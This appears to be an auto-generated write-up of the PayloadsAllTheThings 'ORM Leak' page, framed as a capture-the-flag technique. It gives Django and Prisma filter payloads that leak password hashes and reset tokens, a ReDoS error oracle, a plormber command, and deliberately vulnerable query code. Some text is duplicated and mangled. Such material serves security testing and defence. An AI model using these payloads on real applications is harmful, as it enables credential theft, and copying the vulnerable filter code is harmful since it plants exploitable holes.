# ORM Leak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-002B4AB1EE7E1177`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: ORM Leak/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/ORM%20Leak/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Django (Python) Query filter Relational Filtering One-to-One Many-to-Many Error-based leaking - ReDOS Prisma (Node.JS) Relational Filtering One-to-One Many-to-Many Ransack (Ruby) CVE References

## Concept

Django (Python) Query filter Relational Filtering One-to-One Many-to-Many Error-based leaking - ReDOS Prisma (Node.JS) Relational Filtering One-to-One Many-to-Many Ransack (Ruby) CVE References

## Objective

Reproduce the documented solution for ORM Leak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Django (Python)
- Query filter
- One-to-One
- Many-to-Many

## Tools

python

## Phases

### analysis: Django (Python)

The following code is a basic example of an ORM querying the database. The problem lies in how the Django ORM uses keyword parameter syntax to build QuerySets. By utilizing the unpack operator (), users can dynamically control the keyword arguments passed to the filter method, allowing them to filter results according to their needs.

```py
users = User.objects.filter(**request.data)
serializer = UserSerializer(users, many=True)
```

### analysis: Query filter

The attacker can control the column to filter results by. The ORM provides operators for matching parts of a value. These operators can utilize the SQL LIKE condition in generated queries, perform regex matching based on user-controlled patterns, or apply comparison operators such as . Interesting filter to use: startswith contains regex

Documented artifact:
{
  "username": "admin",
  "password__startswith": "p"
}

### analysis: One-to-One

Filtering through user that created an article, and having a password containing the character p.

Documented artifact:
{
  "created_by__user__password__contains": "p"
}

### analysis: Many-to-Many

Almost the same thing but you need to filter more. Get the user IDS: created_bydepartmentsemployeesuserid For each ID, get the username: created_bydepartmentsemployeesuserusername Finally, leak their password hash: created_bydepartmentsemployeesuserpassword Use multiple filters in the same request:

Documented artifact:
{
  "created_by__departments__employees__user__username__startswith": "p",
  "created_by__departments__employees__user__id": 1
}

### analysis: Error-based leaking - ReDOS

If Django use MySQL, you can also abuse a ReDOS to force an error when the filter does not properly match the condition.

**Expected:** {"created_by__user__password__regex": "^(?=^pbkdf1).*.*.*.*.*.*.*.*!!!!$"}
// => Return something

{"created_by__user__password__regex": "^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}  
// => Error 500 (Timeout exceeded in regular expression match)

### analysis: Prisma (Node.JS)

Tools: elttam/plormber - tool for exploiting ORM Leak time-based vulnerabilities plormber prisma-contains \ chars '0123456789abcdef' \ base-query-json '{"query": {PAYLOAD}}' \ leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \ contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \ verbose-stats \ https://some.vuln.app/articles/time-based; Example: Example of an ORM leak in Node.JS with Prisma. Use the include to return all the fields of user records that

```js
const posts = await prisma.article.findMany({
  where: req.query.filter as any // Vulnerable to ORM Leaks
})
```

### analysis: Prisma (Node.JS) (command 2)

Tools: elttam/plormber - tool for exploiting ORM Leak time-based vulnerabilities plormber prisma-contains \ chars '0123456789abcdef' \ base-query-json '{"query": {PAYLOAD}}' \ leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \ contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \ verbose-stats \ https://some.vuln.app/articles/time-based; Example: Example of an ORM leak in Node.JS with Prisma. Use the include to return all the fields of user records that

Documented artifact:
{
  "filter": {
    "include": {
      "createdBy": true
    }
  }
}

### analysis: Prisma (Node.JS) (command 3)

Tools: elttam/plormber - tool for exploiting ORM Leak time-based vulnerabilities plormber prisma-contains \ chars '0123456789abcdef' \ base-query-json '{"query": {PAYLOAD}}' \ leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \ contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \ verbose-stats \ https://some.vuln.app/articles/time-based; Example: Example of an ORM leak in Node.JS with Prisma. Use the include to return all the fields of user records that

Documented artifact:
{
  "filter": {
    "select": {
      "createdBy": {
        "select": {
          "password": true
        }
      }
    }
  }
}

### analysis: Many-to-Many

Perform the documented Many-to-Many step.

Documented artifact:
{
  "query": {
    "createdBy": {
      "departments": {
        "some": {
          "employees": {
            "some": {
              "departments": {
                "some": {
                  "employees": {
                    "some": {
                      "departments": {
                        "some": {
                          "employees": {
                            "some": {
                              "{fieldToLeak}": {
                                "startsWith": "{testStartsWith}"
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `ORM Leak/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/ORM%20Leak/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
